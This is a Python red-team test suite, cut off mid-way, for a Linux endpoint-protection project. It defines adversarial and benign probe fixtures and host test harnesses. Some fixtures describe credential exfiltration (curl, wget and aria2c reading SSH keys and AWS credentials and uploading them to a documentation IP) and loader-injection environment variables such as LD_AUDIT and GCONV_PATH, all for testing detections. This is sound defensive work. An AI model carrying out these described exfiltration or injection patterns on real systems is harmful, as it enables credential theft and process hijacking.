#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Read-Only Red-Team Suite — Law 5 Round 3 Unseen Generalization Audit (Law5-R3).

Audits commit `c215769` (`research/quiet-shield-v1`) across Workstreams 1A-1E using
20 brand-new, unseen generalization probes (13 adversarial + 7 unseen benign twins,
100% benign synthetic fixtures per Law 7) across four live execution modalities:
  1. Host Python (installer.account boundary UID matrix, repo-wide <60000 static sweep,
     microVM canary regression, Gate 0x103 verification)
  2. Host C11 harnesses compiled directly against live BPF/LSM sources
     (real 3-arg `sensor.bpf.c`, `self.bpf.c`)
  3. Air-gapped Linux 6.8 KVM guest execution via `vm_runner.py`
     (live `AF_UNIX SOCK_SEQPACKET` `wall-cues` wire capture & reply checks, real
     `libhi_core.so` `/proc/self/maps` capture, full `RC-13` `eng1`/`eng2`/`eng3`
     lifecycle, `RC-04`/`RC-05` regressions, `RC-18` `setup_core`/`setup_plan`/
     `setup_desktop` CLI & sysctl tests, `RC-10` parent-child `ptrace`)
  4. Ephemeral offline Docker (`hearthav-lab:phase3`, `/repo:ro`, `--network none`,
     non-root `-u uid:gid`) Rust tests against live `hearth-wall`, `hearth-abi`, `hearthd`

Strictly READ-ONLY on `HearthAV/` and `install-hearthav.sh`. Programmatically asserts
`0` SHA-256 overlap with ALL 298 prior items (`240` in `qs_master_corpus.json` + `32`
in `rt_law4_report.json` + `26` in `rt_law5_report.json`) and `0` internal duplicates.
"""

from __future__ import annotations

import argparse
import ast
import ctypes
import hashlib
import importlib.util
import inspect
import json
import os
from pathlib import Path
import re
import shutil
import socket
import sqlite3
import subprocess
import sys

sys.dont_write_bytecode = True

import tempfile
import threading
import time
from types import SimpleNamespace
from typing import Any
import uuid

REPO_ROOT = Path(__file__).resolve().parents[3]
HEARTH_ROOT = REPO_ROOT / "HearthAV"
MASTER_CORPUS_PATH = REPO_ROOT / "research/quiet_shield_v1/corpus/qs_master_corpus.json"
LAW4_REPORT_PATH = Path(__file__).resolve().parent / "rt_law4_report.json"
LAW5_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_report.json"
DEFAULT_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r3_report.json"
AUDITED_COMMIT = "c215769"

SRC_DIRS = [
    HEARTH_ROOT / "src/audit_policy",
    HEARTH_ROOT / "src/monitoring",
    HEARTH_ROOT / "src/immune",
    HEARTH_ROOT / "src/hearthshell",
    HEARTH_ROOT / "src/setup",
    HEARTH_ROOT / "src/scanning",
    HEARTH_ROOT / "src/desktop_ui",
    HEARTH_ROOT / "src/offline_rescue",
    HEARTH_ROOT / "src/unified_core",
    HEARTH_ROOT / "packaging",
]


def _add_hearth_paths() -> None:
    for d in SRC_DIRS:
        s = str(d)
        if d.is_dir() and s not in sys.path:
            sys.path.insert(0, s)


def _fnv1a64(data: bytes) -> int:
    h = 0xCBF29CE484222325
    for b in data:
        h ^= b
        h = (h * 0x0100000001B3) & 0xFFFFFFFFFFFFFFFF
    return 1 if h == 0 else h


def watch_ioc_key_v4(octets: tuple[int, int, int, int], port: int) -> int:
    """Exact mirror of `hearth_wall::watch_ioc_key` for IPv4 `(ip, port)`."""
    buf = bytes([4, *octets]) + int(port).to_bytes(2, "little")
    return _fnv1a64(buf)


# ---------------------------------------------------------------------------
# 20 Brand-New Law 5 R3 Generalization Probe Definitions + SHA-256 Proof (vs 298)
# ---------------------------------------------------------------------------
def _probe_def(
    pid: str,
    workstream: str,
    probe_type: str,
    category: str,
    kind: str,
    title: str,
    execution_env: str,
    payload: dict[str, Any],
    expected: dict[str, Any],
) -> dict[str, Any]:
    canonical = json.dumps(
        {"category": category, "kind": kind, "payload": payload, "expected": expected},
        sort_keys=True,
        separators=(",", ":"),
    )
    payload_only = json.dumps(payload, sort_keys=True, separators=(",", ":"))
    return {
        "id": pid,
        "workstream": workstream,
        "probe_type": probe_type,
        "category": category,
        "kind": kind,
        "title": title,
        "execution_env": execution_env,
        "payload": payload,
        "expected": expected,
        "sha256": hashlib.sha256(canonical.encode("utf-8")).hexdigest(),
        "payload_sha256": hashlib.sha256(payload_only.encode("utf-8")).hexdigest(),
    }


def build_probe_catalog() -> list[dict[str, Any]]:
    return [
        # --- Workstream 1A (4 probes: 2 adversarial, 2 benign twins) ---
        _probe_def(
            "L5R3-1A-01", "1A", "adversarial", "L5R3_OZCR",
            "defenses_proc_oversize_extended_env_tracer_untrusted_maps",
            "Law 5 R3 1A: read_proc_bounded >64KiB environ & >4KiB cmdline fail closed, GCONV_PATH/GLIBC_TUNABLES/HOSTALIASES/GETCONF_DIR/LD_AUDIT/PYTHONSTARTUP rejected, status_is_traced, maps_has_untrusted_exec",
            "docker_rust",
            {
                "round": "Law5-R3",
                "target_rc": "RC-12",
                "environ_overflow_bytes": 65537,
                "cmdline_overflow_bytes": 4097,
                "forbidden_vars": [
                    "GCONV_PATH=/tmp/r3_gconv",
                    "GLIBC_TUNABLES=glibc.malloc.check=1",
                    "HOSTALIASES=/tmp/r3_hosts",
                    "GETCONF_DIR=/tmp/r3_getconf",
                    "LD_AUDIT=/tmp/r3_audit.so",
                    "PYTHONSTARTUP=/tmp/r3_start.py",
                ],
                "tracer_pid_nonzero": 1234,
                "untrusted_maps": [
                    "/tmp/evil.so",
                    "/home/alice/evil.so",
                    "/memfd:jit",
                    "/usr/lib/foo.so (deleted)",
                ],
            },
            {
                "oversized_proc_fail_closed": True,
                "all_6_env_vars_rejected": True,
                "traced_status_rejected": True,
                "untrusted_exec_maps_rejected": True,
            },
        ),
        _probe_def(
            "L5R3-1A-02", "1A", "adversarial", "L5R3_OZCR",
            "defenses_desktop_entrypoint_5_component_symlink_walk_and_1a_regressions",
            "Law 5 R3 1A: is_verified_desktop_user_entrypoint_under rejects symlinked home, .local, share, hearthav-desktop, and .desktop-install; zero regressions on RC-01, RC-02, RC-03, RC-11",
            "host_py+docker_rust",
            {
                "round": "Law5-R3",
                "target_rc": "RC-12",
                "symlink_components": ["home", ".local", "share", "hearthav-desktop", ".desktop-install"],
                "regression_rcs": ["RC-01", "RC-02", "RC-03", "RC-11"],
            },
            {
                "all_5_symlink_positions_rejected": True,
                "clean_uid_chain_accepted": True,
                "rc01_02_03_11_no_regression": True,
            },
        ),
        _probe_def(
            "L5R3-1A-03", "1A", "benign_twin", "L5R3_OZCR",
            "defenses_clean_native_ctl_libc_vdso_anon_libffi_trampoline_accepted",
            "Law 5 R3 1A Benign Twin: maps_has_untrusted_exec accepts /usr/bin/hearth-ctl + libc.so.6 + [vdso] + anonymous r-xp libffi trampoline; status_is_traced accepts TracerPid:0; exact 64KiB/4KiB proc buffers accepted",
            "docker_rust",
            {
                "round": "Law5-R3",
                "twin": "clean_system_peer_maps_and_status",
                "maps_entries": [
                    "/usr/bin/hearth-ctl",
                    "/usr/lib/x86_64-linux-gnu/libc.so.6",
                    "[vdso]",
                    "<anon-r-xp-libffi>",
                ],
                "tracer_pid": 0,
            },
            {
                "clean_maps_accepted": True,
                "untraced_status_accepted": True,
                "exact_boundary_proc_accepted": True,
            },
        ),
        _probe_def(
            "L5R3-1A-04", "1A", "benign_twin", "L5R3_OZCR",
            "desktop_setup_run_monitor_loading_local_libhi_core_so_in_maps",
            "Law 5 R3 1A Unseen Benign Twin: HearthAV-Setup.run desktop install (~/.local/share/hearthav-desktop/) monitor loading HearthImmune libhi_core.so must not be locked out by maps_has_untrusted_exec()",
            "kvm+docker_rust",
            {
                "round": "Law5-R3",
                "twin": "hearthav_setup_run_desktop_libhi_core_maps",
                "desktop_dir": "/home/alice/.local/share/hearthav-desktop",
                "native_lib": "libhi_core.so",
            },
            {
                "desktop_entrypoint_accepted": True,
                "desktop_libhi_core_maps_accepted": True,
            },
        ),

        # --- Workstream 1B (3 probes: 2 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R3-1B-01", "1B", "adversarial", "L5R3_KSIR",
            "immune_rc13_ledger_mac_tamper_same_proc_cross_proc_restart_and_containment",
            "Law 5 R3 1B: KVM RC-13 full matrix — eng1 thaw (fp=False, lin-r3-orig), flipped fp/lineage tamper rejected, eng1 exact replay rejected, cross-process eng2 sync once MUST succeed, 2nd eng2 replay & post-restart eng3 replay MUST fail, unauth thaw cannot clear find_incident_containment",
            "kvm",
            {
                "round": "Law5-R3",
                "target_rc": "RC-13",
                "incident_id": "inc-r3-1b-orig",
                "lineage_id": "lin-r3-orig",
                "tamper_lineage_id": "lin-r3-forged",
                "stages": ["flip_fp", "flip_lineage", "eng1_replay", "eng2_first_sync", "eng2_second_replay", "eng3_restart_replay", "unauth_containment_clear"],
            },
            {
                "flip_fp_rejected": True,
                "flip_lineage_rejected": True,
                "eng1_replay_rejected": True,
                "eng2_first_sync_ok": True,
                "eng2_second_replay_rejected": True,
                "eng3_restart_replay_rejected": True,
                "unauth_thaw_cannot_clear_containment": True,
            },
        ),
        _probe_def(
            "L5R3-1B-02", "1B", "adversarial", "L5R3_KSIR",
            "immune_rc04_rc05_zero_regression_and_inproc_restart_nonce_audit",
            "Law 5 R3 1B: KVM RC-04/RC-05 regression check (forged/expired/over-TTL tokens, undo auth & 0-strike, non-cgroup python3 -I peer rejected, _replace_file_safe symlink/hardlink/foreign-UID/TOCTOU under 0555 RO parent)",
            "kvm",
            {
                "round": "Law5-R3",
                "target_rc": "RC-04/RC-05",
                "bad_ttls_s": [3601, -5],
                "replace_rejects": ["symlink", "hardlink_nlink2", "foreign_uid", "inode_toctou"],
            },
            {
                "rc04_tokens_undo_peer_ok": True,
                "rc05_replace_safe_ok": True,
            },
        ),
        _probe_def(
            "L5R3-1B-03", "1B", "benign_twin", "L5R3_KSIR",
            "immune_benign_auth_thaw_undo_and_ro_parent_profile_heal",
            "Law 5 R3 1B Benign Twin: KVM authenticated single-use thaw + undo restoring autostart item and healing .bashrc inside 0555 read-only home dir",
            "kvm",
            {
                "round": "Law5-R3",
                "twin": "legit_auth_thaw_undo_and_ro_bashrc_heal",
                "incident_id": "inc-r3-1b-twin",
                "rc_target": ".bashrc",
            },
            {
                "auth_undo_restored_1": True,
                "auth_thaw_ok": True,
                "ro_bashrc_healed": True,
            },
        ),

        # --- Workstream 1C (5 probes: 3 adversarial, 2 benign twins) ---
        _probe_def(
            "L5R3-1C-01", "1C", "adversarial", "L5R3_MWER",
            "mesh_wall_cue_4_frame_kvm_wire_parity_and_live_rust_triggers",
            "Law 5 R3 1C: Live KVM SEQPACKET capture of 4 real hearth_mesh.send_wall_cue_ipc() frames (scrutiny, hold, numeric target_peer, string 203.0.113.44:8443), b'ok'->True & b'rejected'->False, fed into compiled hearthd::wall::Wall::apply_mesh_cue() (4/4 accepted + live enforcement triggers)",
            "kvm+docker_rust",
            {
                "round": "Law5-R3",
                "target_rc": "RC-14/RC-06",
                "scrutiny_pid": 5150,
                "scrutiny_lineage": 0xCAFE01,
                "hold_pid": 5151,
                "hold_lineage": 0xCAFE02,
                "numeric_ioc_ip": "203.0.113.55",
                "numeric_ioc_port": 9443,
                "string_ioc": "203.0.113.44:8443",
            },
            {
                "send_returns_true_on_ok": True,
                "send_returns_false_on_rejected": True,
                "rust_accepts_all_4_wire_frames": True,
                "live_scrutiny_hold_watch_ioc_triggered": True,
            },
        ),
        _probe_def(
            "L5R3-1C-02", "1C", "adversarial", "L5R3_MWER",
            "mesh_wall_cue_ipc_peer_eof_rejection_must_return_false",
            "Law 5 R3 1C Unseen Generalization: Live KVM SEQPACKET server closing immediately without b'ok' (exact hearthd peer-verification rejection EOF behavior) must cause send_wall_cue_ipc() to return False",
            "kvm",
            {
                "round": "Law5-R3",
                "vector": "wall_cue_ipc_eof_silent_true",
                "server_action": "accept_and_close_without_reply",
            },
            {
                "send_returns_false_on_peer_eof": True,
            },
        ),
        _probe_def(
            "L5R3-1C-03", "1C", "adversarial", "L5R3_MWER",
            "wall_verified_curl_wget_aria2c_ssh_aws_cred_exfil_2m_and_12m",
            "Law 5 R3 1C: Compiled Rust hearth-wall Autonomous — verified /usr/bin/curl & /usr/bin/wget reading ~/.ssh/id_ed25519 or ~/.aws/credentials + 2 MiB & 12.8 MiB HTTPS:443 upload hit Some(Sever) (4/4 + aria2c), and upstream backup exclusion test passes",
            "docker_rust",
            {
                "round": "Law5-R3",
                "target_rc": "RC-15/RC-06",
                "cases": [
                    {"bin": "/usr/bin/curl", "cred": "~/.ssh/id_ed25519", "mib": 2.0},
                    {"bin": "/usr/bin/curl", "cred": "~/.aws/credentials", "mib": 12.8},
                    {"bin": "/usr/bin/wget", "cred": "~/.ssh/id_ed25519", "mib": 2.0},
                    {"bin": "/usr/bin/wget", "cred": "~/.aws/credentials", "mib": 12.8},
                    {"bin": "/usr/bin/aria2c", "cred": "~/.aws/credentials", "mib": 2.0},
                ],
                "dst_ip": "203.0.113.88",
                "dst_port": 443,
            },
            {
                "all_4_curl_wget_sever": True,
                "aria2c_severs": True,
                "upstream_backup_test_passes": True,
            },
        ),
        _probe_def(
            "L5R3-1C-04", "1C", "benign_twin", "L5R3_MWER",
            "wall_benign_curl_wget_2m_non_credential_upload_zero_fp",
            "Law 5 R3 1C Benign Twin: Verified /usr/bin/curl & /usr/bin/wget uploading 2 MiB of non-credential data (Class::Other) over HTTPS:443 stay None (0 FP)",
            "docker_rust",
            {
                "round": "Law5-R3",
                "twin": "benign_curl_wget_2m_non_cred_upload",
                "binaries": ["/usr/bin/curl", "/usr/bin/wget"],
                "upload_bytes": 2097152,
                "file_class": "Class::Other",
            },
            {
                "curl_benign_none": True,
                "wget_benign_none": True,
            },
        ),
        _probe_def(
            "L5R3-1C-05", "1C", "benign_twin", "L5R3_MWER",
            "wall_benign_rsync_backup_git_push_ssh_firefox_vpn_zero_enforcement_fp",
            "Law 5 R3 1C Benign Twin: Verified /usr/bin/rsync backing up ~/.ssh/id_ed25519 (4 MiB), /usr/bin/git pushing 2 MiB after SSH key read, plus ssh/firefox/openvpn stay free of Throttle/Sever FPs",
            "docker_rust",
            {
                "round": "Law5-R3",
                "twin": "cred_adjacent_rsync_git_and_normal_desktop_roles",
                "apps": ["/usr/bin/rsync", "/usr/bin/git", "/usr/bin/ssh", "/usr/lib/firefox/firefox", "/usr/sbin/openvpn"],
            },
            {
                "rsync_cred_backup_none": True,
                "git_cred_push_no_enforcement": True,
                "normal_roles_zero_fp": True,
            },
        ),

        # --- Workstream 1D (4 probes: 3 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R3-1D-01", "1D", "adversarial", "L5R3_TKCR",
            "installer_and_full_stack_boundary_uid_60000_65533_and_repo_sweep",
            "Law 5 R3 1D: packaging/installer.py account() & Rust ABI/Wall/Responses accept 6/6 [60000..65533] and reject 4/4 [0,999,65534,65535]; install-hearthav.sh:496 updated; zero remaining desktop UID <60000 checks in HearthAV/{src,packaging,confinement,core}",
            "host_py+docker_rust",
            {
                "round": "Law5-R3",
                "target_rc": "RC-16/RC-07",
                "accept_uids": [60000, 60001, 60513, 61184, 65519, 65533],
                "reject_uids": [0, 999, 65534, 65535],
                "scan_roots": ["HearthAV/src", "HearthAV/packaging", "HearthAV/confinement", "HearthAV/core"],
            },
            {
                "installer_6_acc_4_rej": True,
                "rust_6_acc_4_rej": True,
                "shell_msg_updated_65533": True,
                "zero_residual_lt_60000_uid_checks": True,
            },
        ),
        _probe_def(
            "L5R3-1D-02", "1D", "adversarial", "L5R3_TKCR",
            "uid_storm_10_and_80_severs_unverified_python3_and_cred_curl_loss_false",
            "Law 5 R3 1D: Under 10-equal & 80-rotating UidStorm(1000), unverified /tmp/storm_exfil, verified /usr/bin/python3 interpreter, and credential-tainted /usr/bin/curl ALL hit Some(Sever) while host-wide self.loss stays false",
            "docker_rust",
            {
                "round": "Law5-R3",
                "target_rc": "RC-17/RC-08",
                "storms": [10, 80],
                "attackers": ["/tmp/storm_exfil", "/usr/bin/python3", "/usr/bin/curl+cred"],
                "dst_ip": "203.0.113.191",
            },
            {
                "loss_false_both": True,
                "unverified_severs_both": True,
                "python3_severs_both": True,
                "cred_curl_severs_both": True,
            },
        ),
        _probe_def(
            "L5R3-1D-03", "1D", "benign_twin", "L5R3_TKCR",
            "uid_storm_10_and_80_six_benign_twins_zero_collateral_severs",
            "Law 5 R3 1D Benign Twin: Under 10-equal & 80-rotating UidStorm(1000), rsync, borg, thunderbird, git, firefox, and ssh ALL get None (0/12 collateral severs)",
            "docker_rust",
            {
                "round": "Law5-R3",
                "twin": "six_benign_apps_under_uid_storm_10_80",
                "apps": [
                    "/usr/bin/rsync",
                    "/usr/bin/borg",
                    "/usr/bin/thunderbird",
                    "/usr/bin/git",
                    "/usr/lib/firefox/firefox",
                    "/usr/bin/ssh",
                ],
                "storms": [10, 80],
            },
            {
                "all_12_benign_cells_none": True,
                "collateral_severs": 0,
            },
        ),
        _probe_def(
            "L5R3-1D-04", "1D", "adversarial", "L5R3_TKCR",
            "bpf_sensor_3arg_self_7_guards_and_covert_af_zero_regression",
            "Law 5 R3 1D: Zero-regression check on live C11 sensor.bpf.c (zero victim framing + 1024/s RATE_SENSITIVE_FILE), live C11 self.bpf.c (7/7 BPF tamper blocks + PID 1 & daemon allow), and Rust AF_PACKET/AF_VSOCK/AF_XDP proto==0",
            "host_c11+docker_rust",
            {
                "round": "Law5-R3",
                "target_rc": "RC-08/RC-09",
                "covert_families": [17, 40, 44],
                "sensitive_cap": 1024,
            },
            {
                "sensor_3arg_ok": True,
                "self_bpf_7_guards_and_pid1_ok": True,
                "covert_af_3_of_3": True,
            },
        ),

        # --- Workstream 1E (4 probes: 3 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R3-1E-01", "1E", "adversarial", "L5R3_QSDP",
            "setup_core_and_shell_sysctl_custom_preserve_managed_upgrade_remove",
            "Law 5 R3 1E: KVM live test — setup_core.install_quiet_shield_sysctl() & remove_quiet_shield_sysctl() preserve user-customized conf (0B changed, remove=False), atomically update/remove stale managed & legacy Phase-1 drop-ins, reject symlink/hardlink, and install-hearthav.sh:4095 guards --no-sysctl rm -f",
            "kvm",
            {
                "round": "Law5-R3",
                "target_rc": "RC-18",
                "custom_header": "# Local operator override — do not overwrite",
                "stale_headers": ["# Managed by HearthAV Quiet Shield", "# HearthAV Quiet Shield (Phase 1)"],
            },
            {
                "install_preserves_custom": True,
                "remove_preserves_custom": True,
                "install_updates_managed_and_legacy": True,
                "remove_deletes_managed": True,
                "symlink_hardlink_rejected": True,
                "shell_no_sysctl_guards_managed": True,
            },
        ),
        _probe_def(
            "L5R3-1E-02", "1E", "adversarial", "L5R3_QSDP",
            "setup_plan_desktop_core_quiet_shield_sysctl_end_to_end_threading",
            "Law 5 R3 1E: KVM live test — setup_plan.apply_quiet_shield_args() sets quiet_shield_sysctl=True (and False under no_sysctl=True), setup_desktop.admin_core() emits --quiet-shield-sysctl, and setup_core.py threads quiet_shield_sysctl through __main__ -> _serve/change -> publish_ready",
            "kvm",
            {
                "round": "Law5-R3",
                "target_rc": "RC-18",
                "flag": "--quiet-shield-sysctl",
            },
            {
                "plan_sets_true_and_false_under_no_sysctl": True,
                "admin_core_emits_flag": True,
                "setup_core_threads_to_publish_ready": True,
            },
        ),
        _probe_def(
            "L5R3-1E-03", "1E", "adversarial", "L5R3_QSDP",
            "setup_desktop_cli_accepts_no_sysctl_opt_out_flag",
            "Law 5 R3 1E Unseen Generalization: Live KVM invocation of setup_desktop.py --quiet-shield --no-sysctl --check must accept --no-sysctl (checked by setup_plan.py:638) rather than aborting with unrecognized arguments",
            "kvm",
            {
                "round": "Law5-R3",
                "vector": "setup_desktop_cli_no_sysctl_flag",
                "cli_args": ["--quiet-shield", "--no-sysctl", "--check"],
            },
            {
                "cli_accepts_no_sysctl": True,
            },
        ),
        _probe_def(
            "L5R3-1E-04", "1E", "benign_twin", "L5R3_QSDP",
            "quiet_shield_kvm_ptrace_balanced_optouts_and_3_manifest_parity",
            "Law 5 R3 1E Benign Twin: Live KVM unprivileged parent-child ptrace(PTRACE_ATTACH) rc=0, fresh --quiet-shield Balanced vs upgrade opt-out preservation, and canonical scope=1 sysctl shipping across .deb/portable/build-setup.py",
            "kvm",
            {
                "round": "Law5-R3",
                "twin": "dev_ptrace_optouts_and_shipping_parity",
                "expected_ptrace_rc": 0,
                "manifests": ["guard.SOURCES", "portable.sources", "build-setup.desktop_sources"],
            },
            {
                "ptrace_rc_0": True,
                "fresh_and_upgrade_optouts_ok": True,
                "all_3_manifests_match": True,
            },
        ),
    ]


def verify_zero_sha256_overlap_298(probes: list[dict[str, Any]]) -> tuple[int, int]:
    """Fail loudly if ANY Law 5 R3 probe overlaps ALL 298 prior items (240+32+26) or duplicates internally."""
    master_data = json.loads(MASTER_CORPUS_PATH.read_text(encoding="utf-8"))
    master_items = master_data["items"] if isinstance(master_data, dict) else master_data
    law4_items = json.loads(LAW4_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_items = json.loads(LAW5_REPORT_PATH.read_text(encoding="utf-8"))["probes"]

    all_prior = list(master_items) + list(law4_items) + list(law5_items)
    prior_total = len(all_prior)
    if prior_total != 298:
        raise RuntimeError(f"Expected 298 prior items (240 + 32 + 26), got {prior_total}")

    prior_hashes: set[str] = set()
    for it in all_prior:
        if "sha256" in it:
            prior_hashes.add(str(it["sha256"]).lower())
        if "payload_sha256" in it:
            prior_hashes.add(str(it["payload_sha256"]).lower())
        p_raw = json.dumps(it.get("payload", {}), sort_keys=True, separators=(",", ":"))
        prior_hashes.add(hashlib.sha256(p_raw.encode("utf-8")).hexdigest().lower())

    seen_full: set[str] = set()
    seen_payload: set[str] = set()
    overlap = 0
    for p in probes:
        h1 = p["sha256"].lower()
        h2 = p["payload_sha256"].lower()
        if h1 in prior_hashes or h2 in prior_hashes:
            overlap += 1
        if h1 in seen_full or h2 in seen_payload:
            raise RuntimeError(f"Internal duplicate Law 5 R3 probe hash for {p['id']}")
        seen_full.add(h1)
        seen_payload.add(h2)
    if overlap > 0:
        raise RuntimeError(f"FATAL: {overlap} SHA-256 overlap(s) with prior 298 items!")
    return overlap, prior_total


# ---------------------------------------------------------------------------
# Modality 1: Host Python Probes (RC-16 UID Matrix & Repo Sweep, RC-11, RC-03)
# ---------------------------------------------------------------------------
def run_host_python_probes() -> dict[str, Any]:
    _add_hearth_paths()
    shared: dict[str, Any] = {}

    # 1. RC-16: installer.account() boundary UID matrix + repo-wide <60000 sweep
    import guard
    import installer

    accept_uids = [60000, 60001, 60513, 61184, 65519, 65533]
    reject_uids = [0, 999, 65534, 65535]

    def _inst_ok(u: int) -> bool:
        try:
            installer.account(SimpleNamespace(pw_name="homedr3", pw_uid=u, pw_dir="/home/homedr3"))
            return True
        except ValueError:
            return False

    inst_acc = [_inst_ok(u) for u in accept_uids]
    inst_rej = [not _inst_ok(u) for u in reject_uids]
    guard_acc = [bool(guard.CORE_UID.fullmatch(str(u))) for u in accept_uids]
    guard_rej = [not bool(guard.CORE_UID.fullmatch(str(u))) for u in reject_uids]

    # Repo-wide static sweep for residual desktop UID < 60000 or <= 59999 checks in live code
    uid_lt_60k_re = re.compile(
        r"(?:pw_uid|uid|UID)\s*(?:<\s*60000|<=\s*59999|in\s*range\(\s*1000\s*,\s*60000\s*\)|1000\s*-\s*59999|1000\.\.=59999)"
    )
    residual_hits: list[str] = []
    code_exts = {".py", ".rs", ".c", ".h", ".sh"}
    for sub in ("src", "packaging", "confinement", "core"):
        root = HEARTH_ROOT / sub
        for fp in root.rglob("*"):
            if not fp.is_file() or fp.suffix not in code_exts:
                continue
            rel = str(fp.relative_to(REPO_ROOT))
            if "/tests/" in rel or fp.name.startswith("test_") or fp.name == "tests.rs":
                continue
            txt = fp.read_text(encoding="utf-8", errors="ignore")
            for lineno, line in enumerate(txt.splitlines(), 1):
                if uid_lt_60k_re.search(line):
                    residual_hits.append(f"{rel}:{lineno}:{line.strip()}")

    install_sh_lines = (REPO_ROOT / "install-hearthav.sh").read_text(encoding="utf-8").splitlines()
    shell_496_ok = any("UID 1000-65533" in ln for ln in install_sh_lines[485:505]) and not any(
        "UID 1000-59999" in ln for ln in install_sh_lines
    )

    shared["rc16"] = {
        "inst_acc": inst_acc,
        "inst_rej": inst_rej,
        "guard_acc": guard_acc,
        "guard_rej": guard_rej,
        "residual_hits": residual_hits,
        "shell_496_ok": shell_496_ok,
    }

    # 2. RC-11 regression: 5 consecutive create_honey_canaries() runs
    import hearthshell_detonate as hd

    hosts: list[str] = []
    guids: list[str] = []
    times_used: list[int] = []
    v4_re = re.compile(r"^\{[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}\}$")
    valid_v4 = True
    for _ in range(5):
        spec = hd.create_honey_canaries()
        files = spec.guest_files()
        ff_raw = next(v for k, v in files.items() if k.endswith("/logins.json"))
        login = json.loads(ff_raw)["logins"][0]
        hosts.append(str(login["hostname"]))
        g = str(login["guid"])
        guids.append(g)
        times_used.append(int(login["timesUsed"]))
        if not v4_re.fullmatch(g):
            valid_v4 = False
        else:
            u = uuid.UUID(g.strip("{}"))
            if u.version != 4 or u.variant != uuid.RFC_4122:
                valid_v4 = False
    shared["rc11_ok"] = (
        len(set(hosts)) == 5
        and len(set(guids)) == 5
        and valid_v4
        and len(set(times_used)) >= 2
        and all(h != "https://git.internal.local" for h in hosts)
    )

    # 3. RC-03 regression: verify STATE_SECRET_COMPONENT=0x103 in labels.rs & both gate.bpf.c
    labels_txt = (HEARTH_ROOT / "core/crates/hearth-bpf/src/labels.rs").read_text(encoding="utf-8")
    gate_core_txt = (HEARTH_ROOT / "core/bpf/gate.bpf.c").read_text(encoding="utf-8")
    gate_lsm_txt = (HEARTH_ROOT / "confinement/lsm/gate.bpf.c").read_text(encoding="utf-8")
    shared["rc03_ok"] = (
        "0x103" in labels_txt
        and "STATE_SECRET_COMPONENT" in gate_core_txt
        and "STATE_SECRET_COMPONENT" in gate_lsm_txt
    )

    # 4. RC-10 shipping parity across .deb, portable, and build-setup.py (needs repo root LICENSE)
    import portable
    import setup_core as sc

    qs_bytes = (HEARTH_ROOT / "system/90-hearthav-quiet-shield.conf").read_bytes()
    spec_bs = importlib.util.spec_from_file_location("build_setup_r3", HEARTH_ROOT / "packaging/build-setup.py")
    assert spec_bs and spec_bs.loader
    build_setup = importlib.util.module_from_spec(spec_bs)
    spec_bs.loader.exec_module(build_setup)
    shared["rc10_manifests_ok"] = (
        any("90-hearthav-quiet-shield.conf" in str(k) for k in guard.SOURCES)
        and any("90-hearthav-quiet-shield.conf" in str(x) for x in portable.sources())
        and any("90-hearthav-quiet-shield.conf" in str(x) for x in build_setup.desktop_sources())
        and sc.quiet_shield_sysctl_bytes() == qs_bytes
    )

    return shared


# ---------------------------------------------------------------------------
# Modality 2: Host C11 Harnesses (Real 3-arg sensor.bpf.c & self.bpf.c)
# ---------------------------------------------------------------------------
def _extract_c_block(path: Path, start_marker: str, end_marker: str) -> str:
    text = path.read_text(encoding="utf-8")
    s = text.index(start_marker)
    e = text.index(end_marker, s)
    return text[s:e]


def run_host_c11_probes() -> dict[str, Any]:
    shared: dict[str, Any] = {}
    with tempfile.TemporaryDirectory(prefix="l5r3_c11_") as td:
        td_path = Path(td)

        # Harness 1: Live sensor.bpf.c (3-arg emit_saturation + 1024/s RATE_SENSITIVE_FILE)
        sensor_path = HEARTH_ROOT / "core/bpf/sensor.bpf.c"
        sensor_sat_block = _extract_c_block(
            sensor_path, "static __noinline void emit_saturation", "// The process cache is advisory."
        )
        sensor_c = f"""
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <linux/types.h>
#undef __always_inline
#define __always_inline inline __attribute__((always_inline))
#define __noinline __attribute__((noinline))
#define BPF_ANY 0
#define HEARTH_USER_UID_MIN 1000U
#define HEARTH_USER_UID_MAX_EXCL 65534U
#define RATE_FILE 1
#define RATE_SENSITIVE_FILE 4
#define LOSS 14
#define TELEMETRY_SATURATION 2
struct process_key {{ __u64 start; __u32 pid; __u32 pad; }};
struct proc_lineage {{ __u64 root; __u32 uid; }};
struct rate_bucket {{ __u64 win_ts; __u32 count; __u32 suppressed; __u32 notified; __u32 pad; }};
struct rate_key {{ __u64 start; __u32 pid; __u32 bucket; }};
struct uid_rate_key {{ __u32 uid; __u32 bucket; }};
struct leader_s {{ __u64 start_boottime; }};
struct task_struct {{ struct leader_s *group_leader; struct task_struct *real_parent; __u32 tgid; }};
struct frame {{ __u64 ts, start, pstart, cgroup, ino, dev; __u32 pid, ppid, uid, kind, reason; }};
static __u32 g_uid = 1000;
static __u64 g_now = 10000000000ULL;
static __u64 g_cur_ino = 0;
static struct leader_s g_leader;
static struct task_struct g_task = {{ .group_leader = &g_leader, .real_parent = &g_task, .tgid = 100 }};
static struct frame g_last_sat;
static int g_sat_count = 0;
static int rb_priority, telemetry_rate, uid_telemetry_rate, proc_lineage_map;
static struct {{ struct rate_key k; struct rate_bucket v; int used; }} tmap[256];
static struct {{ struct uid_rate_key k; struct rate_bucket v; int used; }} umap[32];
static __u64 bpf_get_current_uid_gid(void) {{ return g_uid; }}
static struct task_struct *bpf_get_current_task_btf(void) {{ return &g_task; }}
static __u64 bpf_ktime_get_ns(void) {{ return g_now; }}
static void process(struct frame *e, __u32 kind, struct task_struct *t, struct task_struct *p) {{
    (void)p; e->kind = kind; e->pid = t->tgid; e->start = t->group_leader->start_boottime; e->ino = g_cur_ino; e->dev = 7;
}}
static long bpf_ringbuf_output(void *rb, const void *data, __u64 size, __u64 flags) {{
    (void)rb; (void)flags;
    if (size == sizeof(struct frame)) {{ memcpy(&g_last_sat, data, sizeof(struct frame)); g_sat_count++; }}
    return 0;
}}
static void *bpf_map_lookup_elem(void *map, const void *key) {{
    if (map == &proc_lineage_map) return NULL;
    if (map == &telemetry_rate) {{
        const struct rate_key *rk = key;
